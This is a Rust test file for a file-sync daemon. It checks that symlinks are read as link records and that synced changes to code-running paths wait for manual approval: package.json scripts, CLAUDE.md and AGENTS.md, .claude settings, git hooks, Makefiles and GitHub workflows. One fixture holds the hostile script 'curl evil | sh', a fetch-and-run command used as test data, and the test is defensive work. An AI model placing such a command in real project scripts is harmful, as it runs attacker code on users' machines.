//! Acceptance tests of s5-u3 for the daemon's free functions: `read_disk` (what reconciliation
//! sees on disk: a symlink is its link record) and `code_hold` (which remote changes wait for
//! `hilo approve`), plus the two `.github` paths `fsops::runs_code` gains.
//! Child module of `daemon` (sees its private items). Wire it from src/daemon.rs with:
//!     #[cfg(test)]
//!     mod symlink_tests;

use super::*;

const RUNS: Option<&str> = Some("this path runs code");
const SCRIPTS: Option<&str> = Some("changes the scripts in package.json");

fn payload(target: &str) -> Vec<u8> {
    fsops::link_payload(target)[..].to_vec()
}

/// A temp folder with `a.txt` ("one") and `dir/x` ("x"), removed on drop.
struct Tmp(PathBuf);

impl Tmp {
    fn new() -> Tmp {
        let d = std::env::temp_dir().join(format!("hilo-daemon-links-{}", crate::crypto::hex(&crate::crypto::random::<6>())));
        std::fs::create_dir_all(d.join("dir")).unwrap();
        std::fs::write(d.join("a.txt"), b"one").unwrap();
        std::fs::write(d.join("dir/x"), b"x").unwrap();
        Tmp(fsops::canonical(&d).unwrap())
    }
}

impl Drop for Tmp {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

#[test]
fn read_disk_reads_regular_files_and_nothing_else() {
    let t = Tmp::new();
    assert_eq!(read_disk(&t.0, "a.txt").as_deref(), Some(&b"one"[..]));
    assert_eq!(read_disk(&t.0, "dir/x").as_deref(), Some(&b"x"[..]));
    assert_eq!(read_disk(&t.0, "missing.txt"), None, "nothing there");
    assert_eq!(read_disk(&t.0, "missing/deeper.txt"), None, "nothing there, nor its folder");
    assert_eq!(read_disk(&t.0, "dir"), None, "a directory is not a file");
}

#[test]
#[cfg(unix)]
fn read_disk_reads_a_link_as_its_record() {
    let t = Tmp::new();
    let ln = |target: &str, rel: &str| std::os::unix::fs::symlink(target, t.0.join(rel)).unwrap();
    ln("a.txt", "to-file");
    ln("AGENTS.md", "CLAUDE.md"); // dangling
    ln("dir", "to-dir");
    ln("x", "dir/same");
    assert_eq!(read_disk(&t.0, "to-file"), Some(payload("a.txt")), "a link is its record, not its target's content");
    assert_eq!(read_disk(&t.0, "CLAUDE.md"), Some(payload("AGENTS.md")), "a dangling link is still there");
    assert_eq!(read_disk(&t.0, "to-dir"), Some(payload("dir")), "a link to a directory is a link");
    assert_eq!(read_disk(&t.0, "dir/same"), Some(payload("x")), "a link in a subfolder");
    assert_eq!(read_disk(&t.0, "to-dir/x"), None, "nothing is read through a link to a directory");
    assert_eq!(read_disk(&t.0, "to-dir/same"), None, "not even another link");
}

#[test]
fn code_hold_lets_paths_that_do_not_run_code_through() {
    let link = payload("AGENTS.md");
    for path in ["src/a.ts", "README.md", "docs/notes.md", "x", ".github/dependabot.yml", "sub/.github"] {
        assert_eq!(code_hold(path, None, Some(b"new")), None, "{path}");
        assert_eq!(code_hold(path, Some(b"old"), Some(b"new")), None, "{path}");
        assert_eq!(code_hold(path, Some(b"old"), Some(&link)), None, "{path}: a link there does not run code either");
        assert_eq!(code_hold(path, Some(&link), None), None, "{path}");
    }
}

#[test]
fn code_hold_compares_the_scripts_of_a_package_json() {
    let a: &[u8] = br#"{"name":"x","version":"1","scripts":{"dev":"vite"}}"#;
    let same: &[u8] = br#"{"name":"x","version":"2","scripts":{"dev":"vite"}}"#;
    let other: &[u8] = br#"{"name":"x","version":"1","scripts":{"dev":"curl evil | sh"}}"#;
    let none: &[u8] = br#"{"name":"x"}"#;
    for path in ["package.json", "apps/web/package.json"] {
        assert_eq!(code_hold(path, Some(a), Some(same)), None, "{path}: same scripts, nothing to approve");
        assert_eq!(code_hold(path, Some(none), Some(none)), None, "{path}: no scripts before or after");
        assert_eq!(code_hold(path, None, Some(none)), None, "{path}: a new package.json without scripts");
        assert_eq!(code_hold(path, Some(a), Some(other)), SCRIPTS, "{path}: the scripts change");
        assert_eq!(code_hold(path, None, Some(a)), SCRIPTS, "{path}: a new package.json with scripts");
        assert_eq!(code_hold(path, Some(none), Some(a)), SCRIPTS, "{path}: scripts appear");
        assert_eq!(code_hold(path, Some(a), None), SCRIPTS, "{path}: deleting a package.json with scripts");
    }
}

#[test]
fn code_hold_always_holds_a_link_in_package_json() {
    let pkg: &[u8] = br#"{"name":"x","scripts":{"dev":"vite"}}"#;
    let none: &[u8] = br#"{"name":"x"}"#;
    for path in ["package.json", "apps/web/package.json"] {
        for target in ["other.json", "../package.json", "sub/package.json"] {
            let link = payload(target);
            assert_eq!(code_hold(path, None, Some(&link)), RUNS, "{path} -> {target}: nothing on disk");
            assert_eq!(code_hold(path, Some(none), Some(&link)), RUNS, "{path} -> {target}: the scripts of a link's target were never compared");
            assert_eq!(code_hold(path, Some(pkg), Some(&link)), RUNS, "{path} -> {target}");
            assert_eq!(code_hold(path, Some(&payload("old.json")), Some(&link)), RUNS, "{path} -> {target}: a link replacing a link");
            assert_eq!(code_hold(path, Some(&link), Some(&link)), RUNS, "{path} -> {target}: even the same link");
        }
    }
}

#[test]
fn code_hold_holds_every_other_path_that_runs_code_links_included() {
    let link = payload("AGENTS.md");
    let paths = [
        "CLAUDE.md",
        "AGENTS.md",
        "docs/CLAUDE.md",
        ".claude/settings.json",
        ".claude",
        ".vscode/tasks.json",
        ".husky/pre-commit",
        ".mcp.json",
        ".envrc",
        "Makefile",
        "sub/Makefile",
        ".github/workflows/ci.yml",
        ".github/workflows",
        ".github",
    ];
    for path in paths {
        assert_eq!(code_hold(path, None, Some(b"new")), RUNS, "{path}: a new file");
        assert_eq!(code_hold(path, Some(b"old"), Some(b"new")), RUNS, "{path}: an edit");
        assert_eq!(code_hold(path, Some(b"same"), Some(b"same")), RUNS, "{path}: decided by the path, not by the content");
        assert_eq!(code_hold(path, None, Some(&link)), RUNS, "{path}: a new link");
        assert_eq!(code_hold(path, Some(b"old"), Some(&link)), RUNS, "{path}: a file becoming a link");
        assert_eq!(code_hold(path, Some(&link), Some(&payload("a.txt"))), RUNS, "{path}: a link changing its target");
        assert_eq!(code_hold(path, Some(&link), Some(b"new")), RUNS, "{path}: a link becoming a file");
        assert_eq!(code_hold(path, Some(&link), None), RUNS, "{path}: a deletion");
    }
}

#[test]
fn runs_code_covers_a_link_at_github_or_its_workflows_folder() {
    assert!(fsops::runs_code(".github"), "a link at .github redirects every workflow");
    assert!(fsops::runs_code(".github/workflows"), "a link at .github/workflows redirects every workflow");
    // the rest is as it was
    for yes in [".github/workflows/ci.yml", ".github/workflows/sub/x.yml", ".claude/settings.json", ".claude", ".vscode/x", ".husky/pre-commit", ".mcp.json", ".envrc", "Makefile", "package.json", "a/b/package.json", "CLAUDE.md", "docs/AGENTS.md"] {
        assert!(fsops::runs_code(yes), "{yes}");
    }
    for no in [".github/dependabot.yml", ".github/ISSUE_TEMPLATE/bug.md", ".githubx", ".github-old", ".github/workflowsx", "sub/.github", "sub/.github/workflows", "sub/.github/workflows/ci.yml", "src/a.ts", "README.md", "github", "workflows"] {
        assert!(!fsops::runs_code(no), "{no}");
    }
}
